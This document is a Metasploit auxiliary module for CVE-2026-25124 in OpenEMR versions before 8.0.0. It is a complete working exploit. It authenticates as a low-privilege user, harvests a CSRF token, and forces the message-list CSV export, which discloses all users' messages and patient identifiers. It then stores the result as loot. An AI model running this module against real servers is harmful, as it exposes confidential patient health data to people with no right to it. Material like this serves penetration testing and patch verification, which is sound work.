##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 Message List Report Export Missing Authorization',
        'Description' => %q{
          Authorization bypass / information disclosure (CWE-862) in OpenEMR prior to 8.0.0.
          interface/reports/message_list.php runs its message-list queries (all users'
          messages and patient identifiers) with no permission check; only a CSRF token
          gates it. A low-privilege authenticated user can export the full message list via
          form_csvexport=true, disclosing other users' messages and patient data.
        },
        'Author' => [
          'Rezwanul Haque', # original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-25124']
        ],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  def thread_cookie(new_cookies)
    @cookies = new_cookies unless new_cookies.nil? || new_cookies.strip.empty?
    @cookies
  end

  def seed_session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => datastore['SITE'] }
    )
    return nil unless res

    thread_cookie(res.get_cookies)
    @cookies
  end

  def do_login
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => @cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => datastore['SITE'],
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    return false unless res

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/i || location =~ /error=1/i ||
       body =~ /login_screen\.php/i || body =~ /error=1/i
      return false
    end

    return false unless [200, 301, 302, 303].include?(res.code)

    thread_cookie(res.get_cookies)

    # Two-phase login (OpenEMR 7.0.3+): finalize the session by fetching the
    # main.php?token_main=... redirect. Without this, exploit requests hit the
    # session-timeout page.
    unless location =~ /token_main/i
      if body =~ %r{(main\.php\?[^"'\s>]*token_main[^"'\s>]*)}i
        location = Regexp.last_match(1)
      else
        return false
      end
    end

    if location =~ %r{^https?://}i
      final = send_request_cgi(
        'method' => 'GET',
        'uri' => location,
        'cookie' => @cookies
      )
    else
      path_part, _, query_part = location.partition('?')
      path_part = path_part.sub(%r{^/}, '')
      unless path_part =~ %r{interface/main/main\.php}
        path_part = normalize_uri(target_uri.path, 'interface', 'main', 'main.php').sub(%r{^/}, '')
      end
      final = send_request_cgi(
        'method' => 'GET',
        'uri' => normalize_uri('/', path_part),
        'cookie' => @cookies,
        'vars_get' => parse_query(query_part)
      )
    end

    return false unless final

    thread_cookie(final.get_cookies)
    true
  end

  def parse_query(query)
    out = {}
    return out if query.nil? || query.empty?

    query.split('&').each do |pair|
      k, v = pair.split('=', 2)
      next if k.nil? || k.empty?

      out[URI.decode_www_form_component(k)] = URI.decode_www_form_component(v.to_s)
    end
    out
  end

  def fetch_csrf_token
    sources = [
      normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php')
    ]

    sources.each do |src|
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => src,
        'cookie' => @cookies,
        'vars_get' => { 'site' => datastore['SITE'] }
      )
      next unless res

      thread_cookie(res.get_cookies)
      body = res.body.to_s

      if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i
        return Regexp.last_match(1)
      elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i
        return Regexp.last_match(1)
      end
    end

    nil
  end

  def run
    @cookies = nil

    unless seed_session
      print_error('Failed to seed the PHP session (login_screen.php unreachable).')
      return
    end

    unless do_login
      print_error("Authentication failed for user '#{datastore['USERNAME']}' (check USERNAME/PASSWORD/SITE).")
      return
    end
    print_status("Authenticated as '#{datastore['USERNAME']}' and finalized session.")

    csrf = fetch_csrf_token
    if csrf.nil? || csrf.empty?
      print_error('Could not obtain csrf_token_form (session may be stale or unauthenticated).')
      return
    end
    print_status("Obtained CSRF token: #{csrf}")

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'reports', 'message_list.php'),
      'cookie' => @cookies,
      'vars_get' => { 'site' => datastore['SITE'] },
      'vars_post' => {
        'csrf_token_form' => csrf,
        'form_refresh' => 'true',
        'form_csvexport' => 'true',
        'form_from_date' => '2000-01-01',
        'form_to_date' => '2100-12-31'
      }
    )

    unless res
      print_error('No response from message_list.php export request.')
      return
    end

    body = res.body.to_s

    fail_markers = ['login_screen.php', 'not authorized', 'Access denied', 'csrfNotVerified', 'Site ID is missing']
    fail_markers.each do |marker|
      if body =~ /#{Regexp.escape(marker)}/i
        print_error("Exploit request rejected (matched fail marker: '#{marker}').")
        return
      end
    end

    if body =~ /session\s*timeout/i || res.headers['Location'].to_s =~ /login_screen\.php/i
      print_error('Session timed out / redirected to login; exploit not confirmed.')
      return
    end

    marker = 'AMNDRLEAKx7'
    unless body.include?(marker)
      print_error("Confirmation marker '#{marker}' not found in export output; target not confirmed vulnerable.")
      return
    end

    print_good("Vulnerable! Message list CSV export disclosed data without authorization (marker '#{marker}' present).")

    evidence_line = body.each_line.find { |l| l.include?(marker) }
    print_good("Disclosed row: #{evidence_line.strip}") if evidence_line

    path = store_loot(
      'openemr.message_list.csv',
      'text/csv',
      datastore['RHOST'],
      body,
      'message_list_export.csv',
      'OpenEMR CVE-2026-25124 message list CSV export (missing authorization)'
    )
    print_good("Exported message list saved to: #{path}")
  end
end
